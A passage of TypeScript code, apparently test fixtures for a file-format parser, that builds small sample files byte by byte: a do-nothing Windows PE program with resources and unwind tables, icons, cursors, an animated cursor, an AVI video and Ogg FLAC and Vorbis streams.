        v.setUint16(ne + at, value, true);
    out[ne + 0x36] = 2; // Windows
    out.set([0, 3], ne + 0x3e); // Windows 3.00
    const entry = (at: number, length: number, id: number) => [...u16(at >> shift), ...u16(Math.ceil(length / 16)), ...u16(0x1c30), ...u16(0x8000 | id), ...u32(0)];
    out.set([...u16(shift), ...u16(0x800e), ...u16(1), ...u32(0), ...entry(groupAt, group.length, 1), ...u16(0x8003), ...u16(1), ...u32(0), ...entry(iconAt, icon.length, 1), ...u16(0), 0], resTable);
    out.set(name, resident);
    out.set(group, groupAt);
    out.set(icon, iconAt);
    return out;
}

/** UTF-16 text and its closing 0, as Windows' resources store names and strings. */
const utf16z = (s: string) => [...[...s].flatMap((c) => u16(c.charCodeAt(0))), 0, 0];
const pad4 = (b: number[]) => [...b, ...new Array((4 - (b.length % 4)) % 4).fill(0)];

/**
 * A version resource (VS_VERSIONINFO): each node its length, its value's length, its type (1: text, counted in
 * characters), its key, then its value and its children, each on a 4-byte boundary.
 */
export function versionNode(key: string, type: number, value: number[], children: number[][] = []): number[] {
    const head = pad4([0, 0, 0, 0, ...u16(type), ...utf16z(key)]);
    const body = [...head, ...pad4(value), ...children.flatMap(pad4)];
    const valueLength = type === 1 ? value.length / 2 : value.length;
    return [...u16(body.length), ...u16(valueLength), ...body.slice(4)];
}

/**
 * A version resource as a program carries it (32-bit): the fixed numbers (file and product version 1.0.0.0, for
 * 32-bit Windows, a program), one string table in English (US) and Unicode, and the translation list naming it.
 */
export function versionResource(): number[] {
    const strings = [
        ['CompanyName', 'Chimera'],
        ['FileDescription', 'Chimera sample program'],
        ['FileVersion', '1.0.0.0'],
        ['OriginalFilename', 'program-pe.exe'],
        ['ProductName', 'Chimera'],
    ];
    const fixed = [...u32(0xfeef04bd), ...u32(0x10000), ...u32(0x10000), ...u32(0), ...u32(0x10000), ...u32(0), ...u32(0x3f), ...u32(0), ...u32(0x40004), ...u32(1), ...u32(0), ...u32(0), ...u32(0)];
    return versionNode('VS_VERSION_INFO', 0, fixed, [
        versionNode(
            'StringFileInfo',
            1,
            [],
            [
                versionNode(
                    '040904B0',
                    1,
                    [],
                    strings.map(([k, v]) => versionNode(k, 1, utf16z(v)))
                ),
            ]
        ),
        versionNode('VarFileInfo', 1, [], [versionNode('Translation', 0, [...u16(0x409), ...u16(0x4b0)])]),
    ]);
}

/**
 * A 64-bit program's code, from RVA 0x1000, and its exception table and unwind information, from RVA 0x4000. The code is
 * the entry point (which returns 0), then two functions whose starts the table says how to undo, each written as
 * Microsoft's pages on x64 and ARM64 exception handling show them. For x64: one with a __try block, and a jump to the
 * imported __C_specific_handler (whose address is at `handler`); a second part of it; and a C++ one, with a try, its
 * catch, and the tables __CxxFrameHandler3 reads, laid out as Visual C++ does. For ARM64: one with a
 * record of codes, its end not mirroring its start; and one packed into its entry.
 */
function unwindParts(arm64: boolean, handler: number): { code: Uint8Array; pdata: Uint8Array; table: number } {
    const code = new Uint8Array(arm64 ? 0x48 : 0x60);
    if (arm64) {
        const words = (at: number, list: number[]) => code.set(list.flatMap(u32), at);
        words(0, [0x52800000, 0xd65f03c0]); // mov w0, 0; ret
        // stp x29, lr, [sp, -32]!; mov x29, sp; str x19, [sp, 16]; ldr x19, [sp, 16]; ldp x29, lr, [sp], 32; ret
        words(0x10, [0xa9be7bfd, 0x910003fd, 0xf9000bf3, 0xf9400bf3, 0xa8c27bfd, 0xd65f03c0]);
        // stp x19, x20, [sp, -16]!; stp x29, lr, [sp, -16]!; mov x29, sp; ldp x29, lr, [sp], 16; ldp x19, x20, [sp], 16; ret
        words(0x30, [0xa9bf53f3, 0xa9bf7bfd, 0x910003fd, 0xa8c17bfd, 0xa8c153f3, 0xd65f03c0]);
        // 6 instructions, X19 and X20, the frame pointer and return address, 32 bytes of stack.
        const packed = 1 | (6 << 2) | (2 << 16) | (3 << 21) | (2 << 23);
        // 6 instructions, one epilog whose codes start at byte 5, 3 words of codes: save_reg, set_fp, save_fplr_x, end; then the epilog's.
        const header = (6 | (1 << 21) | (5 << 22) | (3 << 27)) >>> 0;
        const pdata = [0x1010, 0x4010, 0x1030, packed, header].flatMap(u32);
        return { code, pdata: Uint8Array.from([...pdata, 0xd0, 0x02, 0xe1, 0x83, 0xe4, 0xd0, 0x02, 0x83, 0xe4, 0, 0, 0]), table: 16 };
    }
    code.set([0x31, 0xc0, 0xc3]); // xor eax, eax; ret
    // push rbx; sub rsp, 0x30; movaps [rsp + 0x20], xmm6
    code.set([0x53, 0x48, 0x83, 0xec, 0x30, 0x0f, 0x29, 0x74, 0x24, 0x20], 0x10);
    // nop (the __try block); movaps xmm6, [rsp + 0x20]; add rsp, 0x30; pop rbx; ret
    code.set([0x90, 0x0f, 0x28, 0x74, 0x24, 0x20, 0x48, 0x83, 0xc4, 0x30, 0x5b, 0xc3], 0x1a);
    code.set([0xff, 0x25, ...u32(handler - 0x102e)], 0x28); // jmp [rip + …], to the handler
    code[0x30] = 0xc3;
    code.set([0x48, 0x83, 0xec, 0x28, 0xe8, ...u32(0x1030 - 0x1049), 0x48, 0x83, 0xc4, 0x28, 0xc3], 0x40); // sub rsp, 0x28; call 0x1030; add rsp, 0x28; ret
    code.set([0x48, 0x83, 0xec, 0x28, 0x48, 0x8d, 0x05, ...u32(0x1049 - 0x105b), 0x48, 0x83, 0xc4, 0x28, 0xc3], 0x50); // sub rsp, 0x28; lea rax, [0x1049]; add rsp, 0x28; ret
    const first = [0x1010, 0x1026, 0x4030];
    // Version 1, both kinds of handler, a prolog of 4 bytes that takes 0x28 of stack; the handler (this program's own), and the C++ tables.
    const cxx = [0x19, 4, 1, 0, 4, 0x42, 0, 0, ...[0x1030, 0x4084].flatMap(u32)];
    const pdata = [
        ...[...first, 0x1030, 0x1031, 0x4054, 0x1040, 0x104e, 0x4064, 0x1050, 0x1060, 0x4074].flatMap(u32),
        // Version 1, an exception handler, a prolog of 10 bytes, 4 slots; XMM6 at 0x20, 0x30 bytes of stack, RBX pushed.
        ...[0x09, 10, 4, 0, 10, 0x68, 2, 0, 5, 0x52, 1, 0x30],
        // The handler, and one __try block, whose __except takes everything.
        ...[0x1028, 1, 0x101a, 0x101b, 1, 0x101b].flatMap(u32),
        // The second part, which goes on in the first.
        ...[0x21, 0, 0, 0, ...first.flatMap(u32)],
        // The C++ function's, and its catch's.
        ...cxx,
        ...cxx,
        // FuncInfo: 2 states, a try, 4 addresses; then what to do in each state (nothing), and the try, with state 0 in it and 1 in its catch.
        ...[0x19930522, 2, 0x40ac, 1, 0x40bc, 4, 0x40e4, 0x20, 0, 1].flatMap(u32),
        ...[0xffffffff, 0, 0xffffffff, 0].flatMap(u32),
        ...[0, 0, 1, 1, 0x40d0].flatMap(u32),
        // The catch: const std::exception &, kept 0x20 up the frame. Then the states: in the try at the call, in the catch at 0x1050.
        ...[9, 0x4108, 0x20, 0x1050, 0x38].flatMap(u32),
        ...[0x1040, 0xffffffff, 0x1044, 0, 0x1049, 0xffffffff, 0x1050, 1, 0].flatMap(u32),
        ...new Array(16).fill(0),
        ...text('.?AVexception@std@@'),
        0,
    ];
    return { code, pdata: Uint8Array.from(pdata), table: 48 };
}

/**
 * A Windows program (PE) in three sections, as a linker lays one out: .text, whose code is `xor eax, eax` and `ret`
 * (it does nothing, and exits at once); .rdata, with the import of KERNEL32's ExitProcess, the export of a function
 * named Hello (the same code), and a CodeView debug entry naming sample.pdb; and .rsrc, with a 16 × 16 icon, its
 * group, and version information. 32-bit, or 64-bit with `wide`. With `rich`, a Rich header (as Microsoft's linker
 * leaves) between the DOS stub and the PE header, with one tool's record and its checksum. With `typeLibrary`, a type
 * library (a TYPELIB resource, named, as OLE's are; only the start of one, "MSFT") in place of the version information.
 * With `payload`, a resource of type PAYLOAD named CONTENT holding it there instead, as LockNote keeps its note.
 * A 64-bit one also has functions that use the stack, and .pdata with how to undo what they do (see unwindParts); with
 * `arm64`, for that processor.
 */
export function windowsProgram({
    wide = false,
    rich = false,
    typeLibrary = false,
    arm64 = false,
    payload,
}: { wide?: boolean; rich?: boolean; typeLibrary?: boolean; arm64?: boolean; payload?: number[] } = {}): Uint8Array {
    const FA = 0x200;
    const SA = 0x1000;
    const up = (n: number, to: number) => Math.ceil(n / to) * to;
    const w = wide ? 8 : 4;
    const pe = rich ? 0xa0 : 0x80;
    const optSize = wide ? 240 : 224;
    const headers = up(pe + 24 + optSize + (wide ? 4 : 3) * 40, FA);

    // .rdata, from RVA 0x2000: the import descriptors (KERNEL32 and the zeros that end them), the lookup and address
    // tables, the hint and name, the library's name; the export directory and its three tables, the names; the debug entry.
    const RD = 0x2000;
    // A 64-bit one imports the C runtime's exception handler too.
    const imported = wide ? ['ExitProcess', '__C_specific_handler'] : ['ExitProcess'];
    const list = (imported.length + 1) * w;
    const at = { desc: 0, ilt: 40, iat: 40 + list, hint: 40 + 2 * list } as Record<string, number>;
    at.dll = at.hint + imported.reduce((sum, name) => sum + up(name.length + 3, 2), 0);
    at.exp = up(at.dll + 13, 4);
    at.eat = at.exp + 40;
    at.enpt = at.eat + 4;
    at.eot = at.enpt + 4;
    at.expName = at.eot + 2;
    at.fnName = at.expName + 11;
    at.dbg = up(at.fnName + 6, 4);
    // A 64-bit one has more debug information: Visual C++'s counts of its features, the linker's pieces, more DLL flags,
    // and (for ARM64) that it's a reproducible build, and the hash of its PDB.
    const piece = (rva: number, size: number, name: string) => [...u32(rva), ...u32(size), ...text(name), ...new Array(4 - (name.length % 4)).fill(0)];
    const hash = Array.from({ length: 32 }, (_, i) => (i * 7 + 3) & 255);
    const extra: [number, number[]][] = !wide
        ? []
        : [
              [12, [0, 3, 2, 1, 2].flatMap(u32)],
              [13, [...text('GCTL'), ...piece(0x1000, 3, '.text$mn'), ...piece(0x1010, 0x20, '.text$x'), ...piece(RD, 40, '.idata$2'), ...piece(0x4000, arm64 ? 0x10 : 0x30, '.pdata')]],
              [20, u32(1)],
              ...(arm64
                  ? ([
                        [16, [...u32(32), ...hash]],
                        [19, [...text('SHA256'), 0, ...hash]],
                    ] as [number, number[]][])
                  : []),
          ];
    at.cv = at.dbg + 28 * (1 + extra.length);
    const cvSize = 4 + 16 + 4 + 11;
    const extraAt: number[] = [];
    let rdataSize = at.cv + cvSize;
    for (const [, bytes] of extra) {
        extraAt.push((rdataSize = up(rdataSize, 4)));
        rdataSize += bytes.length;
    }
    const rdata = new Uint8Array(rdataSize);
    const rv = new DataView(rdata.buffer);
    rv.setUint32(at.desc, RD + at.ilt, true);
    rv.setUint32(at.desc + 12, RD + at.dll, true);
    rv.setUint32(at.desc + 16, RD + at.iat, true);
    let hint = at.hint;
    imported.forEach((name, i) => {
        for (const table of [at.ilt, at.iat]) rv.setUint32(table + i * w, RD + hint, true);
        rdata.set([...u16(0), ...text(name), 0], hint);
        hint += up(name.length + 3, 2);
    });
    rdata.set([...text('KERNEL32.dll'), 0], at.dll);
    for (const [off, v] of [
        [12, RD + at.expName],
        [16, 1],
        [20, 1],
        [24, 1],
        [28, RD + at.eat],
        [32, RD + at.enpt],
        [36, RD + at.eot],
    ])
        rv.setUint32(at.exp + off, v, true);
    rv.setUint32(at.eat, 0x1000, true);
    rv.setUint32(at.enpt, RD + at.fnName, true);
    rdata.set([...text('sample.exe'), 0, ...text('Hello'), 0], at.expName);
    // The debug entry: CodeView (2), its size, where it is in memory and in the file; then "RSDS", a GUID, the age, the path.
    rv.setUint32(at.dbg + 12, 2, true);
    rv.setUint32(at.dbg + 16, cvSize, true);
    rv.setUint32(at.dbg + 20, RD + at.cv, true);
    rv.setUint32(at.dbg + 24, headers + FA + at.cv, true);
    rdata.set([...text('RSDS'), ...Array.from({ length: 16 }, (_, i) => i * 17), ...u32(1), ...text('sample.pdb'), 0], at.cv);
    extra.forEach(([type, bytes], i) => {
        const entry = at.dbg + 28 * (i + 1);
        [type, bytes.length, RD + extraAt[i], headers + FA + extraAt[i]].forEach((x, k) => rv.setUint32(entry + 12 + k * 4, x, true));
        if (type === 19) rv.setUint16(entry + 8, 1, true);
        rdata.set(bytes, extraAt[i]);
    });

    // .rsrc, from RVA 0x3000: the types (icon, icon group, version), a name and a language (English, US) under each, the
    // three leaves, then the icon, the group and the version information.
    const RS = 0x3000;
    const icon = iconDib();
    const group = [...u16(0), ...u16(1), ...u16(1), 16, 16, 16, 0, ...u16(1), ...u16(4), ...u32(icon.length), ...u16(1)];
    const named = payload ? 'PAYLOAD' : typeLibrary ? 'TYPELIB' : '';
    const version = payload ?? (typeLibrary ? [...text('MSFT'), ...u16(2), ...u16(1), ...new Array(56).fill(0)] : versionResource());
    const leaves = 184;
    const iconAt = leaves + 48;
    const groupAt = up(iconAt + icon.length, 4);
    const versionAt = up(groupAt + group.length, 4);
    // A named type's name: its length, then UTF-16.
    const typeName = up(versionAt + version.length, 2);
    const rsrc = new Uint8Array(named ? typeName + 16 + (payload ? 16 : 0) : versionAt + version.length);
    const sv = new DataView(rsrc.buffer);
    const directory = (off: number, id: number, target: number) => {
        sv.setUint16(off + 14, 1, true);
        sv.setUint32(off + 16, id, true);
        sv.setUint32(off + 20, target, true);
    };
    // Named types come before numbered ones.
    sv.setUint16(12, named ? 1 : 0, true);
    sv.setUint16(14, named ? 2 : 3, true);
    const order = named ? [2, 0, 1] : [0, 1, 2];
    order.forEach((i, slot) => {
        sv.setUint32(16 + slot * 8, i === 2 && named ? 0x80000000 | typeName : [3, 14, 16][i], true);
        sv.setUint32(20 + slot * 8, 0x80000000 | (40 + i * 24), true);
    });
    const wideName = (name: string) => [...u16(name.length), ...[...name].flatMap((c) => u16(c.charCodeAt(0)))];
    if (named) rsrc.set(wideName(named), typeName);
    [0, 1, 2].forEach((i) => {
        directory(40 + i * 24, 1, 0x80000000 | (112 + i * 24));
        directory(112 + i * 24, 0x409, leaves + i * 16);
        const [where, size] = [
            [iconAt, icon.length],
            [groupAt, group.length],
            [versionAt, version.length],
        ][i];
        sv.setUint32(leaves + i * 16, RS + where, true);
        sv.setUint32(leaves + i * 16 + 4, size, true);
    });
    if (payload) {
        rsrc.set(wideName('CONTENT'), typeName + 16);
        sv.setUint16(40 + 2 * 24 + 12, 1, true);
        sv.setUint16(40 + 2 * 24 + 14, 0, true);
        sv.setUint32(40 + 2 * 24 + 16, 0x80000000 | (typeName + 16), true);
    }
    rsrc.set(icon, iconAt);
    rsrc.set(group, groupAt);
    rsrc.set(version, versionAt);

    const unwind = wide ? unwindParts(arm64, RD + at.iat + w) : null;
    const sections = [
        { name: '.text', va: 0x1000, data: unwind?.code ?? Uint8Array.from([0x31, 0xc0, 0xc3]), flags: 0x60000020 },
        { name: '.rdata', va: RD, data: rdata, flags: 0x40000040 },
        { name: '.rsrc', va: RS, data: rsrc, flags: 0x40000040 },
        ...(unwind ? [{ name: '.pdata', va: 0x4000, data: unwind.pdata, flags: 0x40000040 }] : []),
    ];
    let filePos = headers;
    const placed = sections.map((s) => {
        const p = { ...s, ptr: filePos, raw: up(s.data.length, FA) };
        filePos += p.raw;
        return p;
    });
    const out = new Uint8Array(filePos);
    const v = new DataView(out.buffer);
    out.set(text('MZ'), 0);
    v.setUint16(2, 0x90, true); // the DOS header's sizes: one page and a bit, as a linker writes them
    v.setUint16(4, 3, true);
    v.setUint16(8, 4, true);
    v.setUint16(0x18, 0x40, true);
    v.setUint32(0x3c, pe, true);
    // The DOS stub: push cs; pop ds; mov dx, 0x0E; mov ah, 9; int 21h (print the message); mov ax, 0x4C01; int 21h (exit).
    out.set([0x0e, 0x1f, 0xba, 0x0e, 0x00, 0xb4, 0x09, 0xcd, 0x21, 0xb8, 0x01, 0x4c, 0xcd, 0x21, ...text('This program needs Windows.\r\n$')], 0x40);
    if (rich) {
        // One record: tool 0x0104, build 30729, used once. The key is the checksum (see pe.ts).
        const tool = (0x0104 << 16) | 30729;
        const rotl = (x: number, n: number) => (n & 31 ? ((x << (n & 31)) | (x >>> (32 - (n & 31)))) >>> 0 : x >>> 0);
        let key = 0x80;
        for (let i = 0; i < 0x80; i++) if (i < 0x3c || i > 0x3f) key = (key + rotl(out[i], i)) >>> 0;
        key = (key + rotl(tool, 1)) >>> 0;
        [0x536e6144, 0, 0, 0, tool, 1].forEach((x, i) => v.setUint32(0x80 + i * 4, (x ^ key) >>> 0, true));
        out.set(text('Rich'), 0x98);
        v.setUint32(0x9c, key, true);
    }
    out.set(text('PE'), pe);
    v.setUint16(pe + 4, arm64 ? 0xaa64 : wide ? 0x8664 : 0x14c, true);
    v.setUint16(pe + 6, sections.length, true);
    v.setUint32(pe + 8, 0x5e0be100, true); // 2020-01-01
    v.setUint16(pe + 20, optSize, true);
    v.setUint16(pe + 22, wide ? 0x0022 : 0x0102, true); // a program; 32-bit (or, 64-bit, large addresses)
    const o = pe + 24;
    v.setUint16(o, wide ? 0x20b : 0x10b, true);
    out[o + 2] = 1; // linker 1.0
    v.setUint32(o + 4, FA, true);
    v.setUint32(
        o + 8,
        placed.slice(1).reduce((sum, s) => sum + s.raw, 0),
        true
    );
    v.setUint32(o + 16, 0x1000, true);
    v.setUint32(o + 20, 0x1000, true);
    if (wide) v.setBigUint64(o + 24, 0x140000000n, true);
    else {
        v.setUint32(o + 24, RD, true);
        v.setUint32(o + 28, 0x400000, true);
    }
    v.setUint32(o + 32, SA, true);
    v.setUint32(o + 36, FA, true);
    v.setUint16(o + 40, 4, true); // Windows 4.0 (95 and NT 4)
    v.setUint16(o + 44, 1, true);
    v.setUint16(o + 48, 4, true);
    v.setUint32(o + 56, unwind ? 0x5000 : 0x4000, true);
    v.setUint32(o + 60, headers, true);
    v.setUint16(o + 68, 2, true); // a window
    const sizes = wide ? [72, 80, 88, 96] : [72, 76, 80, 84];
    [0x100000, 0x1000, 0x100000, 0x1000].forEach((n, i) => (wide ? v.setBigUint64(o + sizes[i], BigInt(n), true) : v.setUint32(o + sizes[i], n, true)));
    const dirs = o + (wide ? 112 : 96);
    v.setUint32(dirs - 4, 16, true);
    for (const [i, rva, size] of [
        [0, RD + at.exp, at.fnName + 6 - at.exp],
        [1, RD + at.desc, 40],
        [2, RS, rsrc.length],
        ...(unwind ? [[3, 0x4000, unwind.table]] : []),
        [6, RD + at.dbg, 28 * (1 + extra.length)],
        [12, RD + at.iat, list],
    ]) {
        v.setUint32(dirs + i * 8, rva, true);
        v.setUint32(dirs + i * 8 + 4, size, true);
    }
    placed.forEach((s, i) => {
        const e = o + optSize + i * 40;
        out.set(text(s.name), e);
        v.setUint32(e + 8, s.data.length, true);
        v.setUint32(e + 12, s.va, true);
        v.setUint32(e + 16, s.raw, true);
        v.setUint32(e + 20, s.ptr, true);
        v.setUint32(e + 36, s.flags, true);
        out.set(s.data, s.ptr);
    });
    return out;
}

/** A 32 × 32 icon at 32 bits a pixel: a disc fading from opaque in the middle to see-through at its edge, with its own alpha. */
export function iconDib32(): number[] {
    const pixels: number[] = [];
    for (let y = 31; y >= 0; y--)
        for (let x = 0; x < 32; x++) {
            const r = Math.hypot(x - 15.5, y - 15.5);
            pixels.push(255 - x * 6, 40 + y * 6, 200, r > 15 ? 0 : Math.round(255 * Math.min(1, (15 - r) / 4)));
        }
    // The mask is all 0s: the alpha says what's see-through.
    const mask = new Array(32 * 4).fill(0);
    return [...u32(40), ...u32(32), ...u32(64), ...u16(1), ...u16(32), ...u32(0), ...u32(pixels.length + mask.length), ...u32(0), ...u32(0), ...u32(0), ...u32(0), ...pixels, ...mask];
}

/** A 32 × 32 arrow at 1 bit a pixel: white with a black edge, its hot spot at the tip (0, 0). */
export function cursorDib(): number[] {
    const inside = (x: number, y: number) => x <= y && x + y < 40 && y < 26;
    const edge = (x: number, y: number) => inside(x, y) && !(inside(x - 1, y) && inside(x + 1, y) && inside(x, y - 1) && inside(x, y + 1));
    const rows: number[] = [];
    const mask: number[] = [];
    for (let y = 31; y >= 0; y--) {
        let color = 0;
        let clear = 0;
        for (let x = 0; x < 32; x++) {
            if (inside(x, y) && !edge(x, y)) color |= 2 ** (31 - x);
            if (!inside(x, y)) clear |= 2 ** (31 - x);
        }
        rows.push(...be32(color));
        mask.push(...be32(clear));
    }
    return [
        ...u32(40),
        ...u32(32),
        ...u32(64),
        ...u16(1),
        ...u16(1),
        ...u32(0),
        ...u32(rows.length + mask.length),
        ...u32(0),
        ...u32(0),
        ...u32(2),
        ...u32(0),
        0,
        0,
        0,
        0,
        255,
        255,
        255,
        0,
        ...rows,
        ...mask,
    ];
}

/** An .ico or .cur: a 6-byte header, a 16-byte entry for each image (width, height, colors, 0, then planes and bits or the hot spot), then the images. */
export function iconFile(images: { image: ArrayLike<number>; width: number; height: number; colors?: number; planes?: number; bits?: number }[], type: 1 | 2 = 1): Uint8Array {
    let at = 6 + images.length * 16;
    const entries = images.flatMap((x) => {
        const e = [x.width & 0xff, x.height & 0xff, x.colors ?? 0, 0, ...u16(x.planes ?? 1), ...u16(x.bits ?? 32), ...u32(x.image.length), ...u32(at)];
        at += x.image.length;
        return e;
    });
    return bytes([0, 0, ...u16(type), ...u16(images.length)], entries, ...images.map((x) => x.image));
}

/** A RIFF chunk: its 4-letter ID, its size, its data, and a byte of padding when the size is odd. */
const riffChunk = (id: string, body: ArrayLike<number>) => [...text(id), ...u32(body.length), ...Array.from(body), ...(body.length & 1 ? [0] : [])];

/**
 * An animated cursor (.ani): its title and author (an odd-length title, so padded), the header, each step's time and the
 * order of its steps, and two frames, each a whole .cur: the arrow, then the fading disc with its hot spot in the middle.
 * It plays arrow, disc, arrow, for 10, 20 and 10 jiffies. `wholeLength` gives the RIFF size as Westwood's tools did,
 * counting the RIFF header's 8 bytes too.
 */
export function animatedCursor({ wholeLength = false }: { wholeLength?: boolean } = {}): Uint8Array {
    const arrow = iconFile([{ image: cursorDib(), width: 32, height: 32, colors: 2, planes: 0, bits: 0 }], 2);
    const disc = iconFile([{ image: iconDib32(), width: 32, height: 32, planes: 16, bits: 16 }], 2);
    const body = [
        ...text('ACON'),
        ...riffChunk('LIST', [...text('INFO'), ...riffChunk('INAM', text('Spinning\0')), ...riffChunk('IART', text('Sample\0'))]),
        ...riffChunk('anih', [...u32(36), ...u32(2), ...u32(3), ...u32(0), ...u32(0), ...u32(0), ...u32(0), ...u32(10), ...u32(3)]),
        ...riffChunk('rate', [...u32(10), ...u32(20), ...u32(10)]),
        ...riffChunk('seq ', [...u32(0), ...u32(1), ...u32(0)]),
        ...riffChunk('LIST', [...text('fram'), ...riffChunk('icon', arrow), ...riffChunk('icon', disc)]),
    ];
    return bytes(text('RIFF'), u32(body.length + (wholeLength ? 8 : 0)), body);
}

/**
 * An AVI video, 8 × 4 in Microsoft RLE at 8 bits, with a 4-color palette and a second of 8-bit sound at 8,000 Hz. Four
 * frames at 4 a second: a key frame (the top two rows color 1, the bottom two color 2), one drawn over it (two pixels
 * of color 3 on the second row from the top, put there by a delta and a run of colors as they are), then a palette
 * change (color 3 to white) and a frame that's empty (the one before it again, in the new colors), and a last key
 * frame of color 0. The sound is in four chunks, one with each frame, and an index lists every chunk.
 */
export function aviVideo(): Uint8Array {
    const W = 8;
    const H = 4;
    // Blue, green, red and a spare byte each: black, blue, green, red.
    const colors = [0, 0, 0, 0, 0xff, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0xc0, 0];
    // From the bottom row up: two rows of color 2, two of color 1, each ending its row; then the end of the picture.
    const key = [8, 2, 0, 0, 8, 2, 0, 0, 8, 1, 0, 0, 8, 1, 0, 0, 0, 1];
    // Move 3 right and 2 up (to the second row from the top), then 3 colors as they are (3, 3, 1), padded; the end.
    const over = [0, 2, 3, 2, 0, 3, 3, 3, 1, 0, 0, 1];
    const blank = [8, 0, 0, 0, 8, 0, 0, 0, 8, 0, 0, 0, 8, 0, 0, 0, 0, 1];
    const tone = Array.from({ length: 8000 }, (_, i) => 128 + Math.round(60 * Math.sin((2 * Math.PI * 440 * i) / 8000)));
    const strh = (type: string, handler: string, scale: number, rate: number, length: number, sampleSize: number) => [
        ...text(type),
        ...text(handler),
        ...u32(0),
        ...u16(0),
        ...u16(0),
        ...u32(0),
        ...u32(scale),
        ...u32(rate),
        ...u32(0),
        ...u32(length),
        ...u32(0),
        ...u32(0xffffffff),
        ...u32(sampleSize),
        ...u16(0),
        ...u16(0),
        ...u16(type === 'vids' ? W : 0),
        ...u16(type === 'vids' ? H : 0),
    ];
    const bitmap = [...u32(40), ...u32(W), ...u32(H), ...u16(1), ...u16(8), ...u32(1), ...u32(0), ...u32(0), ...u32(0), ...u32(4), ...u32(0), ...colors];
    const sound = [...u16(1), ...u16(1), ...u32(8000), ...u32(8000), ...u16(1), ...u16(8), ...u16(0)];
    const hdrl = riffChunk('LIST', [
        ...text('hdrl'),
        ...riffChunk('avih', [...u32(250000), ...u32(0), ...u32(0), ...u32(0x110), ...u32(4), ...u32(0), ...u32(2), ...u32(0), ...u32(W), ...u32(H), ...new Array(16).fill(0)]),
        ...riffChunk('LIST', [...text('strl'), ...riffChunk('strh', strh('vids', 'mrle', 1, 4, 4, 0)), ...riffChunk('strf', bitmap)]),
        ...riffChunk('LIST', [...text('strl'), ...riffChunk('strh', strh('auds', '\0\0\0\0', 1, 8000, 8000, 1)), ...riffChunk('strf', sound)]),
    ]);
    // Palette change: from color 3, 1 color, flags 0, then red, green, blue and flags.
    const change = [3, 1, 0, 0, 255, 255, 255, 0];
    const parts: [string, number[], number][] = [
        ['00dc', key, 0x10],
        ['01wb', tone.slice(0, 2000), 0x10],
        ['00dc', over, 0],
        ['01wb', tone.slice(2000, 4000), 0x10],
        ['00pc', change, 0],
        ['00dc', [], 0],
        ['01wb', tone.slice(4000, 6000), 0x10],
        ['00dc', blank, 0x10],
        ['01wb', tone.slice(6000), 0x10],
    ];
    const movi: number[] = [...text('movi')];
    const index: number[] = [];
    for (const [id, body, flags] of parts) {
        index.push(...text(id), ...u32(flags), ...u32(movi.length), ...u32(body.length));
        movi.push(...riffChunk(id, body));
    }
    const body = [...text('AVI '), ...hdrl, ...riffChunk('LIST', movi), ...riffChunk('idx1', index)];
    return bytes(text('RIFF'), u32(body.length), body);
}

/** A CRC with its top bit first, starting at 0, as Ogg (32 bits) and FLAC (8 and 16) use. */
const topCrc = (data: number[], width: number, polynomial: number) => {
    let r = 0;
    for (const byte of data)
        for (let bit = 7; bit >= 0; bit--) {
            const top = ((r >>> (width - 1)) ^ (byte >> bit)) & 1;
            r = (r << 1) ^ (top ? polynomial : 0);
            if (width < 32) r &= 2 ** width - 1;
        }
    return r >>> 0;
};

/** Writes the pages of one Ogg stream, whose serial number is `serial`, counting them. */
function oggPages(serial: number) {
    let sequence = 0;
    /** A page of whole packets; `open` leaves the last one to go on in the next page. */
    return (flags: number, position: number, packets: number[][], open = false) => {
        const lengths = packets.flatMap((p, i) => [...new Array(Math.floor(p.length / 255)).fill(255), ...(open && i === packets.length - 1 ? [] : [p.length % 255])]);
        const before = [...text('OggS'), 0, flags, ...(position < 0 ? new Array(8).fill(255) : [...u32(position), ...u32(0)]), ...u32(serial), ...u32(sequence++)];
        const after = [lengths.length, ...lengths, ...packets.flat()];
        return [...before, ...u32(topCrc([...before, 0, 0, 0, 0, ...after], 32, 0x04c11db7)), ...after];
    };
}

/** The half second of sound in the Ogg sample: 440 Hz at 8,000 samples per second, 8 bits, signed. */
export const OGG_TONE = Array.from({ length: 4000 }, (_, i) => Math.round(60 * Math.sin((2 * Math.PI * 440 * i) / 8000)));

/**
 * FLAC sound in Ogg (RFC 9639, section 10.1): the stream information, tags that run over two pages, and two frames of
 * 2,000 samples stored as they are ("verbatim"), so nothing is needed to compress them.
 */
export function oggFlac(): Uint8Array {
    const page = oggPages(0x1234);
    const block = (type: number, data: number[]) => [type, ...be32(data.length).slice(1), ...data];
    const size = 2000;
    // The rate takes 20 bits, the channels less 1 3 bits, the bits less 1 5 bits, and the samples 36.
    const information = [...u16be(size), ...u16be(size), 0, 0, 0, 0, 0, 0, ...be32(8000 * 2 ** 12 + (7 << 4)), ...be32(OGG_TONE.length), ...md5(Uint8Array.from(OGG_TONE, (v) => v & 255))];
    const string = (s: string) => [...u32(enc.encode(s).length), ...text(s)];
    const tags = ['TITLE=A tone', `DESCRIPTION=${'La, la, la. '.repeat(30)}`];
    const comments = block(0x84, [...string('.chimera'), ...u32(tags.length), ...tags.flatMap(string)]);
    const frames = [0, 1].map((k) => {
        // One block size; the size is given below (7), 8,000 Hz (4); mono, 8 bits (1); the frame's number and its size less 1.
        const header = [0xff, 0xf8, 0x74, 0x02, k, ...u16be(size - 1)];
        const body = [...header, topCrc(header, 8, 0x07), 0x02, ...OGG_TONE.slice(k * size, (k + 1) * size).map((v) => v & 255)];
        return [...body, ...u16be(topCrc(body, 16, 0x8005))];
    });
    return bytes(
        page(2, 0, [[0x7f, ...text('FLAC'), 1, 0, ...u16be(1), ...text('fLaC'), ...block(0, information)]]),
        page(0, -1, [comments.slice(0, 255)], true),
        page(1, 0, [comments.slice(255)]),
        page(0, size, [frames[0]]),
        page(4, size * 2, [frames[1]])
    );
}

/**
 * Vorbis sound in Ogg: half a second of silence, stereo at 48,000 Hz, in short and long blocks. The setup is the smallest
 * that has a bit of everything; a silent block says so in one bit for each channel, so it takes a byte.
 */
export function oggVorbis(): Uint8Array {
    const page = oggPages(0x5678);
    // Blocks of 256 and 2,048 samples (powers 8 and 11).
    const identification = [1, ...text('vorbis'), ...u32(0), 2, ...u32(48000), ...u32(0), ...u32(0), ...u32(0), 0xb8, 1];
    const string = (s: string) => [...u32(s.length), ...text(s)];
    const comments = [3, ...text('vorbis'), ...string('.chimera'), ...u32(1), ...string('TITLE=Silence'), 1];
    // From its lowest bit: 0 for sound, the mode, and for a long block whether the one before and the one after are long.
    const [short, afterShort, long, beforeShort] = [0b0000, 0b1010, 0b1110, 0b0110];
